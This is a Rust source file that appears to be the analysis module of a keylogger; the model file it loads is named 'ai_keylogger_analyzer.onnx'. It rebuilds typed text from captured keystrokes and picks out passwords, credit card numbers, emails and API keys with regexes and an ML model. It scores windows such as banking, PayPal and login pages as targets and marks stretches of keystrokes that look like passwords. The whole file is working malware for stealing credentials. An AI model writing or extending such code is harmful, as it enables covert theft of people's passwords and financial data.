use ort::{Environment, Session, Value};
use regex::Regex;
use std::collections::HashMap;
use crate::KeystrokeData;

#[derive(Clone)]
pub struct DataAnalyzer {
    session: Option<Session>,
    patterns: HashMap<String, Regex>,
}

#[derive(Debug)]
pub struct AnalysisResult {
    pub sensitive_items: u32,
    pub passwords: u32,
    pub credit_cards: u32,
    pub emails: u32,
    pub api_keys: u32,
    pub confidence_score: f32,
}

impl DataAnalyzer {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        // Try to load AI model, but continue without it if not available
        let session = Self::load_ai_model().ok();

        let mut patterns = HashMap::new();

        // Email pattern
        patterns.insert("email".to_string(),
            Regex::new(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}").unwrap());

        // Credit card patterns (simplified)
        patterns.insert("credit_card".to_string(),
            Regex::new(r"\b\d{4}[\s-]?\d{4}[\s-]?\d{4}[\s-]?\d{4}\b").unwrap());

        // Password-like patterns (long sequences)
        patterns.insert("password".to_string(),
            Regex::new(r"[a-zA-Z0-9!@#$%^&*()]{8,}").unwrap());

        // API key patterns
        patterns.insert("api_key".to_string(),
            Regex::new(r"[a-zA-Z0-9]{32,}").unwrap());

        Ok(DataAnalyzer { session, patterns })
    }

    fn load_ai_model() -> Result<Session, Box<dyn std::error::Error>> {
        let environment = Environment::builder()
            .with_name("keylogger_ai")
            .build()?;

        let model_path = std::env::current_exe()?
            .parent()
            .unwrap()
            .join("ai_keylogger_analyzer.onnx");

        let session = Session::builder()?
            .with_environment(&environment)?
            .with_model_from_file(model_path)?;

        Ok(session)
    }

    pub fn analyze_keystrokes(&self, keystrokes: &[KeystrokeData]) -> AnalysisResult {
        let mut result = AnalysisResult {
            sensitive_items: 0,
            passwords: 0,
            credit_cards: 0,
            emails: 0,
            api_keys: 0,
            confidence_score: 0.0,
        };

        // Convert keystrokes to text
        let text = self.keystrokes_to_text(keystrokes);

        // Pattern-based analysis
        for (pattern_type, regex) in &self.patterns {
            let matches: Vec<_> = regex.find_iter(&text).collect();

            match pattern_type.as_str() {
                "email" => result.emails += matches.len() as u32,
                "credit_card" => result.credit_cards += matches.len() as u32,
                "password" => result.passwords += matches.len() as u32,
                "api_key" => result.api_keys += matches.len() as u32,
                _ => {}
            }

            if !matches.is_empty() {
                result.sensitive_items += matches.len() as u32;
            }
        }

        // AI-based analysis if model is available
        if let Some(session) = &self.session {
            result.confidence_score = self.ai_analyze_text(session, &text);
        }

        result
    }

    fn keystrokes_to_text(&self, keystrokes: &[KeystrokeData]) -> String {
        let mut text = String::new();

        for keystroke in keystrokes {
            // Handle backspace
            if keystroke.key_code == 0x08 && !text.is_empty() {
                text.pop();
            } else if !keystroke.key_char.is_empty() {
                text.push_str(&keystroke.key_char);
            }
        }

        text
    }

    fn ai_analyze_text(&self, session: &Session, text: &str) -> f32 {
        // Prepare input features
        let features = self.extract_text_features(text);

        // Run AI inference
        let input_tensor = Value::from_slice(&features).unwrap();
        let outputs = session.run(vec![input_tensor]).unwrap();

        // Get confidence score
        let output_tensor = outputs.get(0).unwrap();
        let output_data = output_tensor.extract_tensor::<f32>().unwrap();

        output_data[0].max(0.0).min(1.0) // Clamp to [0, 1]
    }

    fn extract_text_features(&self, text: &str) -> Vec<f32> {
        vec![
            text.len() as f32 / 1000.0,                    // Normalized length
            self.count_uppercase(text) as f32 / text.len() as f32, // Uppercase ratio
            self.count_digits(text) as f32 / text.len() as f32,    // Digit ratio
            self.count_special_chars(text) as f32 / text.len() as f32, // Special char ratio
            self.has_email_pattern(text) as u8 as f32,     // Email pattern presence
            self.has_credit_card_pattern(text) as u8 as f32, // CC pattern presence
            self.entropy_score(text),                      // Text entropy
            self.contains_common_passwords(text) as u8 as f32, // Common password detection
        ]
    }

    fn count_uppercase(&self, text: &str) -> usize {
        text.chars().filter(|c| c.is_uppercase()).count()
    }

    fn count_digits(&self, text: &str) -> usize {
        text.chars().filter(|c| c.is_digit(10)).count()
    }

    fn count_special_chars(&self, text: &str) -> usize {
        text.chars().filter(|c| !c.is_alphanumeric() && !c.is_whitespace()).count()
    }

    fn has_email_pattern(&self, text: &str) -> bool {
        self.patterns["email"].is_match(text)
    }

    fn has_credit_card_pattern(&self, text: &str) -> bool {
        self.patterns["credit_card"].is_match(text)
    }

    fn entropy_score(&self, text: &str) -> f32 {
        let mut char_counts = HashMap::new();
        let len = text.len() as f32;

        for c in text.chars() {
            *char_counts.entry(c).or_insert(0) += 1;
        }

        let mut entropy = 0.0;
        for &count in char_counts.values() {
            let p = count as f32 / len;
            entropy -= p * p.log2();
        }

        entropy / 8.0 // Normalize to [0, 1]
    }

    fn contains_common_passwords(&self, text: &str) -> bool {
        let common_passwords = [
            "password", "123456", "qwerty", "admin", "letmein",
            "welcome", "monkey", "dragon", "password1", "qwerty123"
        ];

        let text_lower = text.to_lowercase();
        common_passwords.iter().any(|pwd| text_lower.contains(pwd))
    }

    /// Analyze window context for sensitivity
    pub fn analyze_window_context(&self, window_title: &str, process_name: &str) -> f32 {
        let mut sensitivity_score = 0.0;

        // High-sensitivity applications
        let sensitive_apps = [
            "chrome", "firefox", "edge", "iexplore",
            "outlook", "thunderbird", "skype", "discord",
            "login", "signin", "auth", "bank", "paypal", "credit"
        ];

        let title_lower = window_title.to_lowercase();
        let process_lower = process_name.to_lowercase();

        for app in &sensitive_apps {
            if title_lower.contains(app) || process_lower.contains(app) {
                sensitivity_score += 0.3;
            }
        }

        // Login forms and password fields
        if title_lower.contains("login") || title_lower.contains("password") ||
           title_lower.contains("signin") || title_lower.contains("auth") {
            sensitivity_score += 0.5;
        }

        sensitivity_score.min(1.0)
    }

    /// Detect potential password entry patterns
    pub fn detect_password_pattern(&self, keystrokes: &[KeystrokeData]) -> Vec<(usize, usize)> {
        let mut password_ranges = Vec::new();
        let mut start_idx = None;

        for (i, keystroke) in keystrokes.iter().enumerate() {
            // Look for sequences that might be passwords
            // (consecutive alphanumeric characters with some special chars)
            if keystroke.key_char.chars().any(|c| c.is_alphanumeric()) {
                if start_idx.is_none() {
                    start_idx = Some(i);
                }
            } else if !keystroke.key_char.chars().any(|c| c.is_whitespace() || c == '\n') {
                // End sequence on non-alphanumeric, non-whitespace
                if let Some(start) = start_idx {
                    if i - start >= 6 { // Minimum password length
                        password_ranges.push((start, i));
                    }
                    start_idx = None;
                }
            }
        }

        // Handle sequence that goes to end
        if let Some(start) = start_idx {
            if keystrokes.len() - start >= 6 {
                password_ranges.push((start, keystrokes.len()));
            }
        }

        password_ranges
    }
}